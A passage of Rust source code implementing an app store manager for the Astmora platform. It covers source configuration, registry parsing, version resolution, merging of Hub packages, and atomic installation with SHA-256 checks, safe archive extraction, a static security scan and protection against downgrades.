//! Independent Astmora App Store Manager (`astmora-apps`, `APP.yaml` v1, `_ai/apps/<id>/`).
//!
//! Completely decoupled from the Capabilities/Plugins Market (`astmora-plugins`):
//! - Own config key: `ASTMORA_APP_STORE_SOURCES_JSON`
//! - Own cache root: `<caps_root>/.app-store-cache`
//! - Own install root: `<caps_root>/apps/<id>/` (with `.app-store-meta.json`)
//! - Own `schema_version: 1` `registry.json` with top-level `apps` map
//! - Shares only pure low-level Zero-Trust primitives (`static_scan_pack`, `compute_tree_sha256`,
//!   copy budgets, atomic staging, hardened git sync).

use std::{
    collections::BTreeMap,
    path::{Path, PathBuf},
    time::Duration,
};

use chrono::Utc;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

use crate::{
    capability::{compute_tree_sha256, static_scan_pack},
    config::{ConfigStore, UpsertConfigItem},
    domain::{atomic_write_bytes, atomic_write_json, validate_id},
    plugins::{
        market::{
            apply_source_error, compare_version_keys, copy_dir_filtered, ensure_cached_repo_lf,
            is_writable_local_market_dir, read_bounded_file_to_string, read_bounded_http_bytes,
            remove_dir_transactionally, run_git_sync, safe_rel_path,
            validate_git_branch, validate_market_location, validate_publish_version,
            MarketErrorCode, MarketSyncError, ScopedDirGuard,
        },
        protocol::{AddMarketSourceRequest, PluginMarketSource},
        skill_plugins::MarketInstalledMeta,
    },
    runtime::Runtime,
};

pub const CONFIG_KEY_APP_STORE_SOURCES_JSON: &str = "ASTMORA_APP_STORE_SOURCES_JSON";
pub const APP_STORE_META_FILENAME: &str = ".app-store-meta.json";
pub const LOCAL_DEV_SOURCE_ID: &str = "local-dev";
pub const LOCAL_DEV_LOCK_FILENAME: &str = ".local-dev-lock";
pub const HUB_STORE_SOURCE_ID: &str = "hub-store";
pub const HUB_STORE_SOURCE_NAME: &str = "Astmora 开放平台商店";
const DEFAULT_OFFICIAL_APP_STORE_URL: &str = "https://hub.astmora.ai/store/astmora-apps.git";
const FALLBACK_OFFICIAL_APP_STORE_URL: &str = "https://github.com/astmora/astmora-apps";
const MAX_REGISTRY_BYTES: usize = 4 * 1024 * 1024;
const INTERNAL_KERNEL_IDS: &[&str] = &["session-compact", "wecom-aibot"];

fn app_store_error_message(code: MarketErrorCode) -> &'static str {
    match code {
        MarketErrorCode::NotSynced => "应用商店尚未同步，请点击「同步」或「检查更新」拉取索引",
        MarketErrorCode::StaleLock => {
            "应用商店仓库正被占用或存在残留锁文件，已尝试自动清理，请稍后重试"
        }
        MarketErrorCode::Network => "无法连接应用商店仓库，请检查网络后重试",
        MarketErrorCode::Auth => {
            "应用商店仓库不可访问或尚未公开（公开商店无需登录），请检查商店源地址"
        }
        MarketErrorCode::Parse => "应用商店索引文件格式不正确，请联系商店源维护者",
        MarketErrorCode::Config => "应用商店源地址或分支配置无效，请检查商店源设置",
        MarketErrorCode::Unknown => "同步应用商店失败，请稍后重试",
    }
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct AppStoreItem {
    pub id: String,
    pub source_id: String,
    pub source_name: String,
    pub name: String,
    pub version: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon_url: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub accent_color: Option<String>,
    pub category: String,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub license: String,
    /// Canonical binary app kind: `"native"` (`ui.ui_module`) or `"service"` (`ui.url` / `runtime.ui_path`).
    #[serde(default)]
    pub app_type: String,
    #[serde(default)]
    pub has_native_ui: bool,
    #[serde(default)]
    pub has_agent_bridge: bool,
    #[serde(default)]
    pub has_config_schema: bool,
    #[serde(default)]
    pub runtime_kind: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tree_sha256: Option<String>,
    #[serde(default)]
    pub installed: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_version: Option<String>,
    /// `"apps"` when installed under `_ai/apps/<id>/`, `"plugins"` when still under legacy `_ai/plugins/<id>/`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installed_root: Option<String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub available_versions: Vec<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct AppStoreResponse {
    pub sources: Vec<PluginMarketSource>,
    pub apps: Vec<AppStoreItem>,
}

#[derive(Clone, Debug, Default, Deserialize)]
pub struct InstallAppStoreRequest {
    #[serde(default)]
    pub source_id: Option<String>,
    pub id: String,
    #[serde(default)]
    pub version: Option<String>,
}

#[derive(Clone, Debug, Default, Deserialize)]
pub struct UninstallAppStoreRequest {
    pub id: String,
}

#[derive(Clone, Debug, Default, Deserialize)]
pub struct PublishAppStoreRequest {
    pub id: String,
    #[serde(default)]
    pub source_id: Option<String>,
    #[serde(default)]
    pub version: Option<String>,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct PublishAppStoreResult {
    pub id: String,
    pub name: String,
    pub version: String,
    pub source_id: String,
    pub source_name: String,
    pub tree_sha256: String,
    pub store_path: String,
    pub manifest_file: String,
}

#[derive(Clone, Debug, Deserialize)]
struct AppRegistryFile {
    #[serde(default = "default_app_registry_schema")]
    schema_version: u32,
    #[serde(default)]
    apps: BTreeMap<String, AppRegistryEntry>,
}

fn default_app_registry_schema() -> u32 {
    1
}

#[derive(Clone, Debug, Deserialize)]
struct AppRegistryVersionEntry {
    #[serde(default)]
    git_tag: Option<String>,
    path: String,
    #[serde(default)]
    tree_sha256: Option<String>,
    #[serde(default)]
    sig_ed25519: Option<String>,
    #[serde(default)]
    min_core_version: Option<String>,
}

#[derive(Clone, Debug, Deserialize)]
struct AppRegistryEntry {
    #[serde(default)]
    name: String,
    #[serde(default = "default_version_one")]
    latest: String,
    #[serde(default)]
    icon: Option<String>,
    #[serde(default)]
    icon_file: Option<String>,
    #[serde(default)]
    accent_color: Option<String>,
    #[serde(default = "default_category")]
    category: String,
    #[serde(default)]
    tags: Vec<String>,
    #[serde(default)]
    description: String,
    #[serde(default = "default_license")]
    license: String,
    #[serde(default)]
    app_type: Option<String>,
    #[serde(default)]
    has_native_ui: bool,
    #[serde(default)]
    has_agent_bridge: bool,
    #[serde(default)]
    has_config_schema: bool,
    #[serde(default)]
    runtime_kind: String,
    #[serde(default)]
    versions: BTreeMap<String, AppRegistryVersionEntry>,
}

fn default_version_one() -> String {
    "1.0.0".to_owned()
}

fn default_category() -> String {
    "engineering".to_owned()
}

fn default_license() -> String {
    "Apache-2.0".to_owned()
}

#[derive(Clone, Debug)]
struct LoadedAppStoreSource {
    meta: PluginMarketSource,
    local_root: Option<PathBuf>,
    registry: Option<AppRegistryFile>,
}

fn parse_app_registry_bytes(raw: &[u8]) -> Result<AppRegistryFile, String> {
    let reg: AppRegistryFile =
        serde_json::from_slice(raw).map_err(|e| format!("解析应用商店 registry.json 失败: {e}"))?;
    if reg.schema_version != 1 {
        return Err(format!(
            "不支持的应用商店 schema_version={}（仅支持 1）",
            reg.schema_version
        ));
    }
    Ok(reg)
}

fn sorted_app_version_keys(versions: &BTreeMap<String, AppRegistryVersionEntry>) -> Vec<String> {
    let mut keys: Vec<String> = versions.keys().cloned().collect();
    keys.sort_by(|a, b| compare_version_keys(a, b));
    keys
}

fn resolve_app_version_entry<'a>(
    app_id: &str,
    latest: &str,
    versions: &'a BTreeMap<String, AppRegistryVersionEntry>,
    requested: Option<&str>,
) -> Result<(&'a AppRegistryVersionEntry, String), String> {
    let wanted = requested.map(str::trim).filter(|s| !s.is_empty());
    let version = match wanted {
        Some(v) => v.to_owned(),
        None => latest.to_owned(),
    };
    let ver_entry = versions.get(&version).ok_or_else(|| {
        let known = sorted_app_version_keys(versions).join(", ");
        format!("应用 `{app_id}` 不存在版本 `{version}`（可用版本: {known}）")
    })?;
    Ok((ver_entry, version))
}

fn read_installed_app_version(dest_dir: &Path) -> Option<String> {
    let manifest_path = dest_dir.join(astmora_app_spec::APP_MANIFEST_FILENAME);
    if let Ok(raw) = std::fs::read_to_string(&manifest_path) {
        if let Ok(val) = serde_yaml_ng::from_str::<Value>(&raw) {
            if let Some(ver) = val
                .get("version")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                return Some(ver.to_owned());
            }
        }
    }
    let meta_path = dest_dir.join(APP_STORE_META_FILENAME);
    if let Ok(raw) = std::fs::read_to_string(&meta_path) {
        if let Ok(meta) = serde_json::from_str::<MarketInstalledMeta>(&raw) {
            let ver = meta.version.trim();
            if !ver.is_empty() {
                return Some(ver.to_owned());
            }
        }
    }
    None
}

/// Prevents store/hub sync from silently clobbering a local-dev working app directory
/// or silently downgrading a newer installed version when an explicit rollback was not requested.
pub(crate) fn guard_installed_app_overwrite(
    dest_dir: &Path,
    app_id: &str,
    target_version: &str,
    allow_downgrade: bool,
) -> Result<(), String> {
    if !dest_dir.exists() {
        return Ok(());
    }
    if dest_dir.join(LOCAL_DEV_LOCK_FILENAME).exists() {
        return Err(format!(
            "应用 `{app_id}` 存在本地开发锁（{LOCAL_DEV_LOCK_FILENAME}），已拒绝被应用商店覆盖；如需改由商店托管请先移除该锁文件"
        ));
    }
    let meta_path = dest_dir.join(APP_STORE_META_FILENAME);
    if let Ok(raw) = std::fs::read_to_string(&meta_path) {
        if let Ok(meta) = serde_json::from_str::<MarketInstalledMeta>(&raw) {
            if meta.source_id.trim().eq_ignore_ascii_case(LOCAL_DEV_SOURCE_ID) {
                return Err(format!(
                    "应用 `{app_id}` 当前处于本地开发态（source_id=local-dev），已拒绝被应用商店覆盖；如需改由商店托管请先移除 {APP_STORE_META_FILENAME}"
                ));
            }
        }
    }
    if !allow_downgrade {
        if let Some(installed_ver) = read_installed_app_version(dest_dir) {
            if let (Some(cur), Some(target)) = (
                parse_semver_triplet(&installed_ver),
                parse_semver_triplet(target_version),
            ) {
                if target < cur {
                    return Err(format!(
                        "拒绝静默降级应用 `{app_id}`：当前已安装 v{installed_ver}，目标版本 v{target_version} 更低；如需回滚请显式指定目标版本号"
                    ));
                }
            }
        }
    }
    Ok(())
}

fn replace_app_dir_atomically(
    stage_src: &Path,
    dest_dir: &Path,
    meta: &MarketInstalledMeta,
) -> Result<(), String> {
    let parent = dest_dir
        .parent()
        .ok_or_else(|| format!("无法解析目标目录父路径: {}", dest_dir.display()))?;
    std::fs::create_dir_all(parent)
        .map_err(|e| format!("创建目标父目录失败 `{}`: {e}", parent.display()))?;
    let name = dest_dir
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or_else(|| format!("非法目标目录名: {}", dest_dir.display()))?;
    let uid = uuid::Uuid::new_v4().simple().to_string();
    let tmp_dir = parent.join(format!(".tmp-{name}-{uid}"));
    let bak_dir = parent.join(format!(".bak-{name}-{uid}"));
    let mut guard = ScopedDirGuard {
        path: tmp_dir.clone(),
        armed: true,
    };

    copy_dir_filtered(stage_src, &tmp_dir)?;
    atomic_write_json(&tmp_dir.join(APP_STORE_META_FILENAME), meta)
        .map_err(|e| format!("写入应用商店安装元数据失败: {e}"))?;

    let had_dest = dest_dir.exists();
    if had_dest {
        std::fs::rename(dest_dir, &bak_dir)
            .map_err(|e| format!("备份旧版本应用目录失败 `{}`: {e}", dest_dir.display()))?;
    }
    if let Err(e) = std::fs::rename(&tmp_dir, dest_dir) {
        if had_dest {
            let _ = std::fs::rename(&bak_dir, dest_dir);
        }
        return Err(format!("替换应用目录失败 `{}`: {e}", dest_dir.display()));
    }
    guard.armed = false;
    if had_dest {
        let _ = std::fs::remove_dir_all(&bak_dir);
    }
    Ok(())
}

fn detect_default_official_app_store_location(cap_root: &Path, data_dir: &Path) -> String {
    if let Ok(env_url) = std::env::var("ASTMORA_APPS_REPO_URL") {
        let trimmed = env_url.trim();
        if !trimmed.is_empty() {
            return trimmed.to_owned();
        }
    }
    let mut candidates = Vec::new();
    if let Some(astmora_home) = data_dir.parent() {
        candidates.push(astmora_home.join("astmora-apps"));
    }
    candidates.extend([
        cap_root.join("../astmora-apps"),
        cap_root.join("../../astmora-apps"),
        cap_root.join("../../.astmora/astmora-apps"),
        PathBuf::from("astmora-apps"),
        PathBuf::from("../astmora-apps"),
        PathBuf::from("../../astmora-apps"),
    ]);
    for candidate in candidates {
        if candidate.join("registry.json").is_file() {
            if let Ok(canon) = std::fs::canonicalize(&candidate) {
                return canon.to_string_lossy().to_string();
            }
            return candidate.to_string_lossy().to_string();
        }
    }
    DEFAULT_OFFICIAL_APP_STORE_URL.to_owned()
}

/// Converts a legacy `PLUGIN.yaml` JSON object into a canonical `APP.yaml` (`schema_version: 1`)
/// document when publishing an existing app that hasn't been manually migrated yet.
fn convert_plugin_yaml_to_app_yaml_obj(
    plugin_obj: &serde_json::Map<String, Value>,
    app_id: &str,
    has_skill_md: bool,
) -> serde_json::Map<String, Value> {
    let mut out = serde_json::Map::new();
    out.insert(
        "schema_version".to_owned(),
        json!(astmora_app_spec::APP_MANIFEST_SCHEMA_VERSION),
    );
    out.insert(
        "id".to_owned(),
        plugin_obj
            .get("id")
            .cloned()
            .unwrap_or_else(|| json!(app_id)),
    );
    for key in [
        "name",
        "version",
        "category",
        "tags",
        "license",
        "authors",
        "icon",
        "description",
        "homepage",
    ] {
        if let Some(val) = plugin_obj.get(key) {
            if !val.is_null() {
                out.insert(key.to_owned(), val.clone());
            }
        }
    }
    if let Some(ui) = plugin_obj.get("ui").or_else(|| plugin_obj.get("nav_entry")) {
        if !ui.is_null() {
            out.insert("ui".to_owned(), ui.clone());
        }
    }
    for key in ["contributes", "runtime"] {
        if let Some(val) = plugin_obj.get(key) {
            if !val.is_null() {
                out.insert(key.to_owned(), val.clone());
            }
        }
    }
    let mut agent = plugin_obj
        .get("agent")
        .and_then(|v| v.as_object())
        .cloned()
        .unwrap_or_default();
    if has_skill_md && !agent.contains_key("guide") {
        agent.insert("guide".to_owned(), json!("SKILL.md"));
    }
    if let Some(rt) = plugin_obj.get("required_tools").and_then(|v| v.as_array()) {
        if !rt.is_empty() && !agent.contains_key("required_tools") {
            agent.insert("required_tools".to_owned(), Value::Array(rt.clone()));
        }
    }
    if let Some(ms) = plugin_obj.get("mcp_servers").and_then(|v| v.as_array()) {
        if !ms.is_empty() && !agent.contains_key("mcp_servers") {
            agent.insert("mcp_servers".to_owned(), Value::Array(ms.clone()));
        }
    }
    if !agent.is_empty() {
        out.insert("agent".to_owned(), Value::Object(agent));
    }
    for key in ["permissions", "config_schema", "depends_on", "compatibility"] {
        if let Some(val) = plugin_obj.get(key) {
            if !val.is_null() {
                out.insert(key.to_owned(), val.clone());
            }
        }
    }
    out
}

#[derive(Clone)]
pub struct AppStoreManager {
    config: ConfigStore,
    runtime: Runtime,
    http: reqwest::Client,
}

impl AppStoreManager {
    pub fn new(config: ConfigStore, runtime: Runtime) -> Self {
        let http = reqwest::Client::builder()
            .timeout(Duration::from_secs(12))
            .build()
            .unwrap_or_default();
        Self {
            config,
            runtime,
            http,
        }
    }

    fn cache_root(&self) -> PathBuf {
        self.runtime.capabilities().root().join(".app-store-cache")
    }

    fn official_source(&self) -> PluginMarketSource {
        let cap_root = self.runtime.capabilities().root();
        let data_dir = self.runtime.agents().paths().data_dir();
        let location = detect_default_official_app_store_location(cap_root, data_dir);
        let writable = is_writable_local_market_dir(&location);
        PluginMarketSource {
            id: "official".to_owned(),
            name: "Astmora 官方应用商店".to_owned(),
            location,
            branch: "main".to_owned(),
            builtin: true,
            writable,
            last_synced_at: None,
            last_error: None,
            last_error_code: None,
        }
    }

    pub fn load_sources(&self) -> Vec<PluginMarketSource> {
        let mut sources = vec![self.official_source()];
        let Ok((views, _)) = self.config.list_views(None) else {
            return sources;
        };
        let Some(item) = views
            .into_iter()
            .find(|v| v.key == CONFIG_KEY_APP_STORE_SOURCES_JSON)
        else {
            return sources;
        };
        if !item.enabled || item.value.trim().is_empty() {
            return sources;
        }
        if let Ok(saved) = serde_json::from_str::<Vec<PluginMarketSource>>(&item.value) {
            for mut s in saved {
                if s.id == "official" {
                    sources[0].last_synced_at =
                        s.last_synced_at.or(sources[0].last_synced_at.clone());
                    sources[0].last_error = s.last_error;
                    sources[0].last_error_code = s.last_error_code;
                } else {
                    s.writable = is_writable_local_market_dir(&s.location);
                    sources.push(s);
                }
            }
        }
        for s in &mut sources {
            s.writable = is_writable_local_market_dir(&s.location);
        }
        sources
    }

    fn save_sources(&self, sources: &[PluginMarketSource]) -> Result<(), String> {
        let json_str =
            serde_json::to_string(sources).map_err(|e| format!("序列化应用商店源失败: {e}"))?;
        self.config
            .upsert_item(UpsertConfigItem {
                key: CONFIG_KEY_APP_STORE_SOURCES_JSON.to_owned(),
                value: json_str,
                category: Some("runtime".to_owned()),
                description: Some("Astmora 独立应用商店源清单".to_owned()),
                is_secret: Some(false),
                inject_env: Some(false),
                enabled: Some(true),
                preserve_secret_if_empty: false,
            })
            .map_err(|e| format!("保存应用商店源失败: {e}"))?;
        Ok(())
    }

    pub fn add_source(
        &self,
        req: AddMarketSourceRequest,
    ) -> Result<Vec<PluginMarketSource>, String> {
        let id = req.id.trim().to_owned();
        validate_id(&id).map_err(|e| format!("无效商店源 ID: {e}"))?;
        if id == "official" {
            return Err("`official` 为内置官方应用商店源，请使用其他 ID 添加自定义源".to_owned());
        }
        let location = validate_market_location(req.location.trim())?;
        let name = req
            .name
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or(&id)
            .to_owned();
        let branch = validate_git_branch(
            req.branch
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or("main"),
        )?;
        let writable = is_writable_local_market_dir(&location);

        let mut sources = self.load_sources();
        if let Some(existing) = sources.iter_mut().find(|s| s.id == id) {
            existing.name = name;
            existing.location = location;
            existing.branch = branch;
            existing.writable = writable;
            existing.last_error = None;
            existing.last_error_code = None;
        } else {
            sources.push(PluginMarketSource {
                id,
                name,
                location,
                branch,
                builtin: false,
                writable,
                last_synced_at: None,
                last_error: None,
                last_error_code: None,
            });
        }
        self.save_sources(&sources)?;
        Ok(sources)
    }

    pub fn remove_source(&self, id: &str) -> Result<Vec<PluginMarketSource>, String> {
        validate_id(id).map_err(|e| format!("无效商店源 ID: {e}"))?;
        if id == "official" {
            return Err("官方默认应用商店源不可移除".to_owned());
        }
        let mut sources = self.load_sources();
        let before = sources.len();
        sources.retain(|s| s.id != id);
        if sources.len() == before {
            return Err(format!("未找到商店源 `{id}`"));
        }
        let cache_dir = self.cache_root().join(id);
        if cache_dir.is_dir() {
            let _ = std::fs::remove_dir_all(&cache_dir);
        }
        self.save_sources(&sources)?;
        Ok(sources)
    }

    async fn read_source_registry(
        &self,
        mut src: PluginMarketSource,
        force_sync: bool,
    ) -> LoadedAppStoreSource {
        let local_path = PathBuf::from(&src.location);
        if local_path.is_dir() {
            let reg_path = local_path.join("registry.json");
            match read_bounded_file_to_string(&reg_path, MAX_REGISTRY_BYTES)
                .and_then(|raw| parse_app_registry_bytes(raw.as_bytes()))
            {
                Ok(reg) => {
                    src.last_error = None;
                    src.last_error_code = None;
                    if src.last_synced_at.is_none() || force_sync {
                        src.last_synced_at = Some(Utc::now().to_rfc3339());
                    }
                    return LoadedAppStoreSource {
                        meta: src,
                        local_root: Some(local_path),
                        registry: Some(reg),
                    };
                }
                Err(e) => {
                    apply_source_error(
                        &mut src,
                        MarketSyncError::new(
                            MarketErrorCode::Parse,
                            app_store_error_message(MarketErrorCode::Parse),
                            e,
                        ),
                    );
                    return LoadedAppStoreSource {
                        meta: src,
                        local_root: Some(local_path),
                        registry: None,
                    };
                }
            }
        }

        if (src.location.starts_with("http://") || src.location.starts_with("https://"))
            && !src.location.ends_with(".git")
        {
            let base = src.location.trim_end_matches('/');
            let reg_url = if base.ends_with("registry.json") {
                base.to_owned()
            } else {
                format!("{base}/registry.json")
            };
            if let Ok(resp) = self.http.get(&reg_url).send().await {
                if resp.status().is_success() {
                    match read_bounded_http_bytes(resp, MAX_REGISTRY_BYTES)
                        .await
                        .and_then(|raw| parse_app_registry_bytes(&raw))
                    {
                        Ok(reg) => {
                            src.last_error = None;
                            src.last_error_code = None;
                            src.last_synced_at = Some(Utc::now().to_rfc3339());
                            return LoadedAppStoreSource {
                                meta: src,
                                local_root: None,
                                registry: Some(reg),
                            };
                        }
                        Err(e) => {
                            apply_source_error(
                                &mut src,
                                MarketSyncError::new(
                                    MarketErrorCode::Parse,
                                    app_store_error_message(MarketErrorCode::Parse),
                                    e,
                                ),
                            );
                        }
                    }
                }
            }
        }

        let cache_dir = self.cache_root().join(&src.id);
        if force_sync {
            let sync_res = match run_git_sync(&src.location, &src.branch, &cache_dir).await {
                Ok(()) => Ok(()),
                Err(primary_err) if src.id == "official" => {
                    let alt_url = if src.location.contains("hub.astmora.ai") {
                        Some(FALLBACK_OFFICIAL_APP_STORE_URL)
                    } else if src.location.contains("github.com/astmora/astmora-apps") {
                        Some(DEFAULT_OFFICIAL_APP_STORE_URL)
                    } else {
                        None
                    };
                    if let Some(alt) = alt_url {
                        tracing::warn!(
                            primary = %src.location,
                            fallback = %alt,
                            detail = %primary_err.detail,
                            "primary official app store sync failed; retrying mirror"
                        );
                        run_git_sync(alt, &src.branch, &cache_dir).await
                    } else {
                        Err(primary_err)
                    }
                }
                Err(err) => Err(err),
            };
            if let Err(err) = sync_res {
                let mapped = MarketSyncError::new(
                    err.code,
                    app_store_error_message(err.code),
                    err.detail,
                );
                apply_source_error(&mut src, mapped);
                return LoadedAppStoreSource {
                    meta: src,
                    local_root: None,
                    registry: None,
                };
            }
        }

        if cache_dir.join("registry.json").is_file() {
            let reg_path = cache_dir.join("registry.json");
            match read_bounded_file_to_string(&reg_path, MAX_REGISTRY_BYTES)
                .and_then(|raw| parse_app_registry_bytes(raw.as_bytes()))
            {
                Ok(reg) => {
                    src.last_error = None;
                    src.last_error_code = None;
                    if src.last_synced_at.is_none() || force_sync {
                        src.last_synced_at = Some(Utc::now().to_rfc3339());
                    }
                    return LoadedAppStoreSource {
                        meta: src,
                        local_root: Some(cache_dir),
                        registry: Some(reg),
                    };
                }
                Err(e) => {
                    apply_source_error(
                        &mut src,
                        MarketSyncError::new(
                            MarketErrorCode::Parse,
                            app_store_error_message(MarketErrorCode::Parse),
                            format!("解析缓存应用索引失败: {e}"),
                        ),
                    );
                }
            }
        } else if src.last_error.is_none() {
            src.last_error = Some(app_store_error_message(MarketErrorCode::NotSynced).to_owned());
            src.last_error_code = Some(MarketErrorCode::NotSynced.as_str().to_owned());
        }

        LoadedAppStoreSource {
            meta: src,
            local_root: None,
            registry: None,
        }
    }

    pub async fn sync_sources(&self) -> AppStoreResponse {
        let sources = self.load_sources();
        let mut loaded = Vec::with_capacity(sources.len());
        let mut updated_meta = Vec::with_capacity(sources.len());
        for src in sources {
            let item = self.read_source_registry(src, true).await;
            updated_meta.push(item.meta.clone());
            loaded.push(item);
        }
        let _ = self.save_sources(&updated_meta);
        self.build_store_response(loaded)
    }

    pub async fn list_store(&self) -> AppStoreResponse {
        let sources = self.load_sources();
        let mut loaded = Vec::with_capacity(sources.len());
        for src in sources {
            loaded.push(self.read_source_registry(src, false).await);
        }
        self.build_store_response(loaded)
    }

    /// Merges Hub-approved local app packages (`source_id = "hub-store"`) into an `AppStoreResponse`.
    /// When the Hub hosts a newer or equal approved version of an app already listed in a Git/local
    /// store source, that card is upgraded in-place so users see the newest version without duplicates.
    pub fn merge_hub_store_packages(
        &self,
        resp: &mut AppStoreResponse,
        hub_packages: Vec<astmora_mesh::HubStorePackageView>,
    ) {
        let approved: Vec<astmora_mesh::HubStorePackageView> = hub_packages
            .into_iter()
            .filter(|p| p.review_status == "approved")
            .collect();
        if approved.is_empty() {
            return;
        }

        if !resp.sources.iter().any(|s| s.id == HUB_STORE_SOURCE_ID) {
            resp.sources.push(PluginMarketSource {
                id: HUB_STORE_SOURCE_ID.to_owned(),
                name: HUB_STORE_SOURCE_NAME.to_owned(),
                location: "hub://store-packages".to_owned(),
                branch: "approved".to_owned(),
                builtin: true,
                writable: false,
                last_synced_at: Some(Utc::now().to_rfc3339()),
                last_error: None,
                last_error_code: None,
            });
        }

        // Group approved versions by app_id and pick the highest version.
        let mut grouped: BTreeMap<String, Vec<astmora_mesh::HubStorePackageView>> = BTreeMap::new();
        for pkg in approved {
            grouped.entry(pkg.app_id.clone()).or_default().push(pkg);
        }

        for (app_id, mut versions) in grouped {
            versions.sort_by(|a, b| compare_version_keys(&a.version, &b.version));
            let available_versions: Vec<String> =
                versions.iter().map(|p| p.version.clone()).collect();
            let Some(latest) = versions.pop() else {
                continue;
            };
            let installed_info = self.detect_installed_app_info(&app_id);

            if let Some(existing) = resp.apps.iter_mut().find(|a| a.id == app_id) {
                if compare_version_keys(&latest.version, &existing.version)
                    != std::cmp::Ordering::Less
                {
                    existing.source_id = HUB_STORE_SOURCE_ID.to_owned();
                    existing.source_name = HUB_STORE_SOURCE_NAME.to_owned();
                    existing.name = latest.name;
                    existing.version = latest.version;
                    if !latest.icon.trim().is_empty() {
                        existing.icon = Some(latest.icon);
                    }
                    if !latest.category.trim().is_empty() {
                        existing.category = latest.category;
                    }
                    if !latest.tags.is_empty() {
                        existing.tags = latest.tags;
                    }
                    if !latest.description.trim().is_empty() {
                        existing.description = latest.description;
                    }
                    existing.has_native_ui = latest.has_native_ui || existing.has_native_ui;
                    existing.app_type = if existing.has_native_ui {
                        "native".to_owned()
                    } else {
                        "service".to_owned()
                    };
                    existing.runtime_kind = latest.runtime_kind;
                    existing.tree_sha256 = Some(latest.package_sha256);
                    existing.installed = installed_info.is_some();
                    existing.installed_version =
                        installed_info.as_ref().and_then(|(v, _)| v.clone());
                    existing.installed_root = installed_info.map(|(_, r)| r);
                    for v in available_versions {
                        if !existing.available_versions.contains(&v) {
                            existing.available_versions.push(v);
                        }
                    }
                    existing
                        .available_versions
                        .sort_by(|a, b| compare_version_keys(a, b));
                }
            } else {
                resp.apps.push(AppStoreItem {
                    id: app_id,
                    source_id: HUB_STORE_SOURCE_ID.to_owned(),
                    source_name: HUB_STORE_SOURCE_NAME.to_owned(),
                    name: latest.name,
                    version: latest.version,
                    icon: if latest.icon.trim().is_empty() {
                        None
                    } else {
                        Some(latest.icon)
                    },
                    icon_url: None,
                    accent_color: None,
                    category: if latest.category.trim().is_empty() {
                        "general".to_owned()
                    } else {
                        latest.category
                    },
                    tags: latest.tags,
                    description: latest.description,
                    license: "Apache-2.0".to_owned(),
                    app_type: if latest.has_native_ui {
                        "native".to_owned()
                    } else {
                        "service".to_owned()
                    },
                    has_native_ui: latest.has_native_ui,
                    has_agent_bridge: !latest.permissions.bridge_scopes.is_empty()
                        || latest.runtime_kind == "http_service",
                    has_config_schema: false,
                    runtime_kind: latest.runtime_kind,
                    tree_sha256: Some(latest.package_sha256),
                    installed: installed_info.is_some(),
                    installed_version: installed_info.as_ref().and_then(|(v, _)| v.clone()),
                    installed_root: installed_info.map(|(_, r)| r),
                    available_versions,
                });
            }
        }
        resp.apps.sort_by(|a, b| a.id.cmp(&b.id));
    }

    /// Safely verifies SHA-256, extracts a Hub-downloaded `.tar.gz` local app archive, runs
    /// Zero-Trust `static_scan_pack`, and installs/upgrades it atomically into `_ai/apps/<id>/`.
    pub async fn install_hub_package_archive(
        &self,
        app_id: &str,
        version: &str,
        expected_sha256: Option<&str>,
        archive_bytes: &[u8],
    ) -> Result<String, String> {
        self.install_hub_package_archive_with_options(
            app_id,
            version,
            expected_sha256,
            archive_bytes,
            false,
        )
        .await
    }

    pub async fn install_hub_package_archive_with_options(
        &self,
        app_id: &str,
        version: &str,
        expected_sha256: Option<&str>,
        archive_bytes: &[u8],
        allow_downgrade: bool,
    ) -> Result<String, String> {
        validate_id(app_id).map_err(|e| format!("无效应用 ID: {e}"))?;
        let dest_dir = self.runtime.capabilities().apps_dir().join(app_id);
        guard_installed_app_overwrite(&dest_dir, app_id, version, allow_downgrade)?;
        if archive_bytes.is_empty() {
            return Err("下载的应用包为空".to_owned());
        }
        let actual_archive_sha = sha256_hex_lower(archive_bytes);
        if let Some(expected) = expected_sha256.map(str::trim).filter(|s| !s.is_empty()) {
            if !actual_archive_sha.eq_ignore_ascii_case(expected) {
                return Err(format!(
                    "应用 `{app_id}` v{version} 压缩包 SHA-256 校验失败: 期望 {expected}, 实际 {actual_archive_sha}"
                ));
            }
        }

        let stage = tempfile::tempdir().map_err(|e| format!("创建临时解压目录失败: {e}"))?;
        let stage_path = stage.path().to_path_buf();
        let bytes_owned = archive_bytes.to_vec();
        let content_root = tokio::task::spawn_blocking(move || {
            extract_tar_gz_safely(&bytes_owned, &stage_path)
        })
        .await
        .map_err(|e| format!("解压应用包任务异常: {e}"))??;

        let tree_sha = compute_tree_sha256(&content_root)
            .map_err(|e| format!("计算应用文件树 SHA-256 失败: {e}"))?;
        let scan = static_scan_pack(&content_root)
            .map_err(|e| format!("执行应用安全扫描失败: {e}"))?;
        if scan.blocked || !scan.passed {
            let reasons: Vec<String> = scan
                .findings
                .into_iter()
                .map(|f| format!("[{}] {}", f.rule, f.detail))
                .collect();
            return Err(format!(
                "应用 `{app_id}` 未通过零信任安全检查: {}",
                reasons.join("; ")
            ));
        }

        let dest_dir = self.runtime.capabilities().apps_dir().join(app_id);
        let meta = MarketInstalledMeta {
            source_id: HUB_STORE_SOURCE_ID.to_owned(),
            source_name: HUB_STORE_SOURCE_NAME.to_owned(),
            version: version.to_owned(),
            tree_sha256: Some(tree_sha),
            installed_at: Utc::now().to_rfc3339(),
        };
        replace_app_dir_atomically(&content_root, &dest_dir, &meta)?;

        let legacy_dir = self.runtime.capabilities().plugins_dir().join(app_id);
